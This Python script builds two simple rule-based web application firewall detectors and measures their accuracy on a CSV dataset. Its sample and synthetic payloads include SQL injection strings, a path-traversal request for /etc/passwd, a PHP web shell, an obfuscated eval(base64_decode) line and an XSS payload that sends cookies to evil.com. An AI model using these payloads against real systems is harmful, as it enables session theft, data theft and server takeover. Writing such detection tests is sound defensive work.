# Step 1: Load Dataset
import pandas as pd

# Load your WAF data
df = pd.read_csv("dataset.csv") 
print("Web Application Firewall Datasets Loaded:")
print(df)
print("\n" + "="*80 + "\n")

# Step 2: Write Algorithms for WAF threat detection

class WAFThreatChecker:
    def __init__(self):
        self.threat_chains = {
            'sql': {
                'next': ['injection', 'database', 'query'],
                'classification': 'SQL Injection Attack'
            },
            'xss': {
                'next': ['cross-site', 'script', 'javascript'],
                'classification': 'XSS Attack'
            },
            'csrf': {
                'next': ['cross-site', 'request', 'forgery'],
                'classification': 'CSRF Attack'
            },
            'injection': {
                'next': ['command', 'code', 'os'],
                'classification': 'Code Injection Attack'
            },
            'dos': {
                'next': ['denial', 'service', 'flood'],
                'classification': 'DDoS Attack'
            },
            'bruteforce': {
                'next': ['password', 'login', 'credential'],
                'classification': 'Brute Force Attack'
            }
        }

    def detect_threat(self, payload):
        # Normalize input
        payload = payload.lower().strip()
        
        # SQL Injection patterns
        sql_patterns = ["' OR '1'='1", "UNION SELECT", "DROP TABLE", "INSERT INTO", "SELECT * FROM"]
        if any(pattern.lower() in payload for pattern in sql_patterns):
            return 'SQL Injection Attack'
        
        # XSS patterns
        xss_patterns = ["<script>", "javascript:", "onload=", "alert(", "document.cookie"]
        if any(pattern.lower() in payload for pattern in xss_patterns):
            return 'XSS Attack'
        
        # Command Injection patterns
        cmd_patterns = ["; ls", "| cat", "&& whoami", "`id`", "system("]
        if any(pattern.lower() in payload for pattern in cmd_patterns):
            return 'Command Injection Attack'
        
        # Path Traversal patterns
        path_patterns = ["../etc/passwd", "..\\windows\\", "../../", "%2e%2e%2f"]
        if any(pattern.lower() in payload for pattern in path_patterns):
            return 'Path Traversal Attack'
        
        return 'Normal Traffic'

# Interactive usage
waf_checker = WAFThreatChecker()
user_input = input('Enter HTTP payload to analyze: ')
result = waf_checker.detect_threat(user_input)
print(f"Threat Detection: {result}")

print("\n" + "="*80 + "\n")

class WAFRuleBasedAI:
    def __init__(self):
        self.rules = {
            ("sql", "injection", "union"): ("SQL Injection", 0.95),
            ("script", "alert", "xss"): ("XSS Attack", 0.90),
            ("csrf", "token", "forgery"): ("CSRF Attack", 0.85),
            ("command", "injection", "exec"): ("Command Injection", 0.92),
            ("path", "traversal", "../"): ("Path Traversal", 0.88),
            ("dos", "flood", "requests"): ("DDoS Attack", 0.89),
            ("bruteforce", "login", "password"): ("Brute Force", 0.87),
            ("file", "upload", "malicious"): ("Malicious File Upload", 0.86)
        }

    def add_rule(self, patterns, attack_type, certainty):
        self.rules[patterns] = (attack_type, certainty)

    def analyze_payload(self, payload):
        # Clean and process payload
        payload_clean = payload.lower()
        
        threat_scores = {}
        
        for rule_patterns, (attack_type, certainty) in self.rules.items():
            pattern_count = sum(1 for pattern in rule_patterns if pattern in payload_clean)
            if pattern_count > 0:
                threat_scores[attack_type] = certainty * (pattern_count / len(rule_patterns))
        
        if threat_scores:
            # Get the highest scoring threat
            max_threat = max(threat_scores.items(), key=lambda x: x[1])
            if max_threat[1] > 0.5:  # Confidence threshold
                return f"{max_threat[0]} (Confidence: {max_threat[1]*100:.1f}%)"
        
        return "Normal Traffic (No threats detected)"

# Create an instance of the WAF AI
waf_ai = WAFRuleBasedAI()

# Add new WAF rules
waf_ai.add_rule(("php", "shell", "exec"), "Web Shell", 0.94)
waf_ai.add_rule(("header", "injection", "crlf"), "HTTP Header Injection", 0.82)

# Test the WAF AI
print("Testing WAF Threat Detection AI:")
test_payloads = [
    "admin' OR '1'='1'--",
    "<script>alert('XSS')</script>",
    "GET /../../../etc/passwd HTTP/1.1",
    "normal login request",
    "<?php system($_GET['cmd']); ?>",
    "username=test&password=123"
]

for payload in test_payloads:
    print(f"Payload: {payload}")
    print(f"Analysis: {waf_ai.analyze_payload(payload)}\n")

# Step 3: Create instances 
ai1 = WAFRuleBasedAI()
ai2 = WAFThreatChecker()

# Step 4: Apply lambda function to WAF dataset
print("Applying AI analysis to WAF datasets...")

# For the dataset analysis, we'll use the description to simulate payload analysis
# We'll create synthetic payload data based on dataset descriptions
def generate_payload_from_description(description):
    desc_lower = description.lower()
    if 'sql' in desc_lower or 'injection' in desc_lower:
        return "admin' UNION SELECT username, password FROM users--"
    elif 'xss' in desc_lower or 'cross-site' in desc_lower:
        return "<script>document.location='http://evil.com/?c='+document.cookie</script>"
    elif 'ddos' in desc_lower or 'denial' in desc_lower:
        return "GET / HTTP/1.1\r\n" * 1000
    elif 'phishing' in desc_lower:
        return "http://fake-bank-login.com/login.php"
    elif 'malware' in desc_lower:
        return "<?php eval(base64_decode('ZGllKGhlYWRlcnMoJ0NvbnRlbnQtVHlwZT...')); ?>"
    else:
        return "GET /index.html HTTP/1.1"

# Add synthetic payload column for demonstration
df["synthetic_payload"] = df["description"].apply(generate_payload_from_description)

# Apply AI analysis
df["AI1_Threat_Detection"] = df["synthetic_payload"].apply(lambda x: ai1.analyze_payload(x))
df["AI2_Threat_Detection"] = df["synthetic_payload"].apply(lambda x: ai2.detect_threat(x))

# Step 5: Calculate accuracy - create expected threat labels based on dataset type
def get_expected_threat_label(description):
    desc_lower = description.lower()
    if any(word in desc_lower for word in ['sql', 'injection']):
        return 'SQL Injection'
    elif any(word in desc_lower for word in ['xss', 'cross-site']):
        return 'XSS Attack'
    elif any(word in desc_lower for word in ['ddos', 'denial']):
        return 'DDoS Attack'
    elif any(word in desc_lower for word in ['malware', 'infection']):
        return 'Malicious File Upload'
    elif any(word in desc_lower for word in ['phishing']):
        return 'Phishing Attempt'
    else:
        return 'Normal Traffic'

df["expected_threat"] = df["description"].apply(get_expected_threat_label)

# Calculate accuracy
df["AI1_Correct"] = df.apply(lambda row: row["expected_threat"] in row["AI1_Threat_Detection"], axis=1)
df["AI2_Correct"] = df["AI2_Threat_Detection"] == df["expected_threat"]

ai1_accuracy = df["AI1_Correct"].mean()
ai2_accuracy = df["AI2_Correct"].mean()

# Step 6: Print the accuracy using mean
print("\n" + "="*80)
print("WEB APPLICATION FIREWALL THREAT DETECTION RESULTS")
print("="*80)
print(df[["dataset_name", "category", "expected_threat", "AI1_Threat_Detection", "AI2_Threat_Detection"]])

print(f"\nWAF RuleBasedAI Accuracy: {ai1_accuracy * 100:.2f}%")
print(f"WAF ThreatChecker Accuracy: {ai2_accuracy * 100:.2f}%")

# Additional analysis
print("\n" + "="*50)
print("DETAILED ANALYSIS:")
print("="*50)
print(f"Total web attacks analyzed: {len(df)}")
print(f"WAF RuleBasedAI correct detections: {df['AI1_Correct'].sum()}")
print(f"WAF ThreatChecker correct detections: {df['AI2_Correct'].sum()}")

# Show threat detection performance
print("\n" + "="*50)
print("THREAT DETECTION BREAKDOWN:")
print("="*50)
for threat_type in df['expected_threat'].unique():
    threat_data = df[df['expected_threat'] == threat_type]
    ai1_acc = threat_data['AI1_Correct'].mean()
    ai2_acc = threat_data['AI2_Correct'].mean()
    count = len(threat_data)
    print(f"{threat_type:.<25} Count: {count:.<3} AI1: {ai1_acc*100:.1f}% | AI2: {ai2_acc*100:.1f}%")

# Sample payload analysis demonstration
print("\n" + "="*50)
print("SAMPLE PAYLOAD ANALYSIS:")
print("="*50)
sample_data = df[["dataset_name", "synthetic_payload", "AI1_Threat_Detection", "AI2_Threat_Detection"]].head(3)
for idx, row in sample_data.iterrows():
    print(f"\nDataset: {row['dataset_name']}")
    print(f"Payload: {row['synthetic_payload'][:100]}...")
    print(f"AI1: {row['AI1_Threat_Detection']}")
    print(f"AI2: {row['AI2_Threat_Detection']}")